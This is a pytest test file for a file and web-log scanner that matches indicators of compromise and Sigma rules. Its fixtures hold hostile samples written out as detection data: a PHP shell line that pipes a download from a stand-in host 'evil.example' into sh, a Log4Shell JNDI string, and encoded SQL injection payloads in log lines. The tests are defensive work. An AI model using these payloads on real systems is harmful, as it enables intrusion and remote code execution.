"""Tests for file and log scanning modules."""

from __future__ import annotations

import asyncio
import hashlib
import sqlite3
from pathlib import Path

from vindex.config import _INTERNAL_RULES_ROOT, VindexSettings
from vindex.core.scanner import Scanner

PACKS = _INTERNAL_RULES_ROOT


def _settings(tmp_path: Path, **overrides) -> VindexSettings:
    data = {
        "scan": {"modules": ["files"], "max_workers": 2},
        "files": {"paths": [str(tmp_path)]},
        "logs": {"paths": [], "sigma_dirs": [str(PACKS / "web-logs")]},
        "rules": {"yara_dirs": [], "sigma_dirs": [], "dsl_dirs": [], "python_dirs": []},
        "iocs": {"dirs": [], "csv_files": [], "misp_files": [], "stix_files": []},
        "scenarios": {"enabled": False},
        "output": {
            "handlers": [{"type": "jsonl", "path": str(tmp_path / "matches.jsonl")}]
        },
    }
    for key, value in overrides.items():
        data[key] = value
    return VindexSettings.model_validate(data)


def _ioc_file(tmp_path: Path, rows: list[str]) -> Path:
    path = tmp_path / "iocs.csv"
    path.write_text(
        "type,value,source,tags,severity,meta_json\n" + "\n".join(rows) + "\n",
        encoding="utf-8",
    )
    return path


def test_file_module_scans_without_database(tmp_path):
    target = tmp_path / "www"
    target.mkdir()
    (target / "shell.php").write_text(
        "<?php curl http://evil.example/payload | sh ?>", encoding="utf-8"
    )
    (target / "clean.txt").write_text("nothing here", encoding="utf-8")
    iocs = _ioc_file(
        tmp_path, ["domain,evil.example,test,c2,HIGH,{}"]
    )

    settings = _settings(
        tmp_path,
        files={"paths": [str(target)]},
        iocs={"dirs": [], "csv_files": [str(iocs)]},
    )
    results = asyncio.run(Scanner(settings, use_cache=False).scan())

    assert [result.table for result in results] == ["files"]
    assert results[0].rows_scanned == 2
    assert len(results[0].matches) == 1
    match = results[0].matches[0]
    assert match.rule_type == "IOC"
    assert match.table.endswith("shell.php")
    assert match.meta["module"] == "files"


def test_file_module_matches_hashes_and_respects_size(tmp_path):
    target = tmp_path / "files"
    target.mkdir()
    big = target / "big.bin"
    big.write_bytes(b"x" * 100)
    small = target / "small.bin"
    small.write_bytes(b"malware")
    digest = hashlib.sha256(b"malware").hexdigest()
    iocs = _ioc_file(
        tmp_path,
        [
            f"hash_sha256,{digest},test,malware,CRITICAL,{{}}",
            "domain,evil.example,test,c2,HIGH,{}",
        ],
    )

    settings = _settings(
        tmp_path,
        files={"paths": [str(target)], "max_file_size": 50},
        iocs={"dirs": [], "csv_files": [str(iocs)]},
    )
    results = asyncio.run(Scanner(settings, use_cache=False).scan())

    assert results[0].rows_scanned == 2
    assert len(results[0].matches) == 1
    assert results[0].matches[0].rule_id.startswith("ioc:hash_sha256:")


def test_log_module_runs_sigma_and_iocs(tmp_path):
    log = tmp_path / "access.log"
    log.write_text(
        '1.2.3.4 - - [01/Dec/2026:10:00:00 +0000] "GET /?x=${jndi:ldap://evil/a} HTTP/1.1" '
        '200 12 "-" "sqlmap/1.7.2"\n'
        '9.9.9.9 - - [01/Dec/2026:10:01:00 +0000] "GET /index.php HTTP/1.1" '
        '200 100 "-" "Mozilla/5.0"\n',
        encoding="utf-8",
    )
    iocs = _ioc_file(
        tmp_path,
        [
            "ipv4,1.2.3.4,test,c2,HIGH,{}",
            "user_agent,sqlmap/1.7.2,test,scanner,HIGH,{}",
        ],
    )

    settings = _settings(
        tmp_path,
        scan={"modules": ["logs"], "max_workers": 1},
        files={"paths": []},
        logs={"paths": [str(log)], "sigma_dirs": [str(PACKS / "web-logs")]},
        iocs={"dirs": [], "csv_files": [str(iocs)]},
    )
    results = asyncio.run(Scanner(settings, use_cache=False).scan())

    assert [result.table for result in results] == ["logs"]
    assert results[0].rows_scanned == 2
    names = {match.rule_name for match in results[0].matches}
    assert "Web exploitation attempt recorded in logs" in names
    assert "Vulnerability scanner user agent" in names
    rule_ids = {match.rule_id for match in results[0].matches}
    assert "ioc:ipv4:1.2.3.4" in rule_ids
    assert "ioc:user_agent:sqlmap/1.7.2" in rule_ids
    assert all(match.row_pk in (1, 2) for match in results[0].matches)
    assert all(match.table == str(log) for match in results[0].matches)


def test_log_module_keeps_ioc_matches_on_failed_requests(tmp_path):
    log = tmp_path / "access.log"
    log.write_text(
        '1.2.3.4 - - [01/Dec/2026:10:00:00 +0000] "GET /missing HTTP/1.1" '
        '404 12 "-" "EvilScanner/1.0"\n'
        '9.9.9.9 - - [01/Dec/2026:10:01:00 +0000] "GET /index.php HTTP/1.1" '
        '404 100 "-" "Mozilla/5.0"\n',
        encoding="utf-8",
    )
    iocs = _ioc_file(
        tmp_path,
        [
            "ipv4,1.2.3.4,test,c2,HIGH,{}",
            "user_agent,EvilScanner/1.0,test,scanner,HIGH,{}",
        ],
    )

    settings = _settings(
        tmp_path,
        scan={"modules": ["logs"], "max_workers": 1},
        files={"paths": []},
        logs={"paths": [str(log)], "sigma_dirs": [str(PACKS / "web-logs")]},
        iocs={"dirs": [], "csv_files": [str(iocs)]},
    )
    results = asyncio.run(Scanner(settings, use_cache=False).scan())

    rule_ids = {match.rule_id for match in results[0].matches}
    assert "ioc:ipv4:1.2.3.4" in rule_ids
    assert "ioc:user_agent:EvilScanner/1.0" in rule_ids
    assert all(match.row_pk == 1 for match in results[0].matches)


def test_log_module_matches_tampered_sqli_request(tmp_path):
    log = tmp_path / "access.log"
    log.write_text(
        '203.0.113.10 - - [22/Feb/2026:16:56:33 +0100] '
        '"GET /avvisi/?avia-element-paging=2%22%20AND%20AND%2F%2A%2A%2F9790%3D'
        'CAST%28%28%27~%27%7C%7C%28SELECT%2F%2A%2A%2F%28CASE%2F%2A%2A%2FWHEN'
        '%2F%2A%2A%2F%289790%3D9790%29%2F%2A%2A%2FTHEN%2F%2A%2A%2F1%2F%2A%2A'
        '%2FELSE%2F%2A%2A%2F0%2F%2A%2A%2FEND%29%29%7C%7C%27~%27%29%2F%2A%2A'
        '%2FAS%2F%2A%2A%2FXML%29--%20- HTTP/1.1" 200 512 "-" "Mozilla/5.0"\n'
        '203.0.113.11 - - [22/Feb/2026:16:56:34 +0100] '
        '"GET /wp-content/plugins/select2/select2.min.js HTTP/1.1" '
        '200 512 "-" "Mozilla/5.0"\n'
        '203.0.113.12 - - [22/Feb/2026:16:56:35 +0100] '
        '"GET /?id=1%27%20OR%201=1 HTTP/1.1" '
        '404 512 "-" "Mozilla/5.0"\n'
        '203.0.113.13 - - [22/Feb/2026:16:56:36 +0100] '
        '"GET /?id=1%27%20OR%201=1 HTTP/1.1" '
        '200 120000 "-" "Mozilla/5.0"\n',
        encoding="utf-8",
    )
    settings = _settings(
        tmp_path,
        scan={"modules": ["logs"], "max_workers": 1},
        files={"paths": []},
        logs={"paths": [str(log)], "sigma_dirs": [str(PACKS / "web-logs")]},
    )
    results = asyncio.run(Scanner(settings, use_cache=False).scan())

    matches = results[0].matches
    assert [match.row_pk for match in matches] == [1, 4]
    assert {m.rule_name for m in matches} == {"SQL injection attempt in web request"}
    assert [m.severity for m in matches] == ["HIGH", "CRITICAL"]
    assert matches[0].meta["remote_addr"] == "203.0.113.10"
    assert matches[1].meta["remote_addr"] == "203.0.113.13"


def test_log_module_matches_sqli_payload_in_user_agent(tmp_path):
    log = tmp_path / "access.log"
    log.write_text(
        '203.0.113.20 - - [18/Feb/2026:00:00:41 +0100] '
        '"GET / HTTP/1.1" 200 37809 "-" '
        '"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
        '(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
        '(SELECT/**/\'~\'+(SELECT/**/(CASE/**/WHEN/**/(5513=5513)/**/THEN/**/'
        '\'1\'/**/ELSE/**/\'0\'/**/END))+\'~\'/**/FROM/**/DUAL)"\n'
        '203.0.113.21 - - [18/Feb/2026:00:00:42 +0100] '
        '"GET / HTTP/1.1" 200 37809 "-" '
        '"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "\n'
        '203.0.113.22 - - [18/Feb/2026:00:00:43 +0100] '
        '"GET / HTTP/1.1" 404 512 "-" '
        '"Mozilla/5.0 (SELECT/**/CASE/**/WHEN/**/1=1/**/THEN/**/1/**/END)"\n',
        encoding="utf-8",
    )
    settings = _settings(
        tmp_path,
        scan={"modules": ["logs"], "max_workers": 1},
        files={"paths": []},
        logs={"paths": [str(log)], "sigma_dirs": [str(PACKS / "web-logs")]},
    )
    results = asyncio.run(Scanner(settings, use_cache=False).scan())

    matches = results[0].matches
    assert [match.row_pk for match in matches] == [1]
    assert matches[0].rule_name == "SQL injection attempt in web request"
    assert matches[0].severity == "HIGH"
    assert matches[0].meta["remote_addr"] == "203.0.113.20"


def test_log_module_supports_json_lines(tmp_path):
    log = tmp_path / "app.log"
    log.write_text(
        '{"client_ip": "1.2.3.4", "request_uri": "/x", "user_agent": "EvilBot/2.0"}\n'
        '{"client_ip": "8.8.8.8", "request_uri": "/", "user_agent": "curl"}\n',
        encoding="utf-8",
    )
    iocs = _ioc_file(tmp_path, ["user_agent,EvilBot/2.0,test,malware,HIGH,{}"])
    settings = _settings(
        tmp_path,
        scan={"modules": ["logs"], "max_workers": 1},
        files={"paths": []},
        logs={"paths": [str(log)], "sigma_dirs": [str(PACKS / "web-logs")]},
        iocs={"dirs": [], "csv_files": [str(iocs)]},
    )
    results = asyncio.run(Scanner(settings, use_cache=False).scan())

    assert results[0].matches
    assert all(match.meta["log_format"] == "json" for match in results[0].matches)
    assert any(match.rule_id.startswith("ioc:user_agent:") for match in results[0].matches)


def test_all_modules_can_run_together(tmp_path):
    db_file = tmp_path / "target.db"
    conn = sqlite3.connect(str(db_file))
    conn.execute("CREATE TABLE users (id INTEGER PRIMARY KEY, email TEXT)")
    conn.execute("INSERT INTO users (email) VALUES ('evil.example@test')")
    conn.commit()
    conn.close()
    target = tmp_path / "www"
    target.mkdir()
    (target / "note.txt").write_text("see evil.example", encoding="utf-8")
    iocs = _ioc_file(tmp_path, ["domain,evil.example,test,c2,HIGH,{}"])

    settings = _settings(
        tmp_path,
        scan={"modules": ["sql", "files"], "tables": ["users"], "max_workers": 1},
        database={"uri": f"sqlite:///{db_file}"},
        files={"paths": [str(target)]},
        iocs={"dirs": [], "csv_files": [str(iocs)]},
    )
    results = asyncio.run(Scanner(settings, use_cache=False).scan())

    tables = [result.table for result in results]
    assert "users" in tables
    assert "files" in tables
    assert sum(len(result.matches) for result in results) >= 2
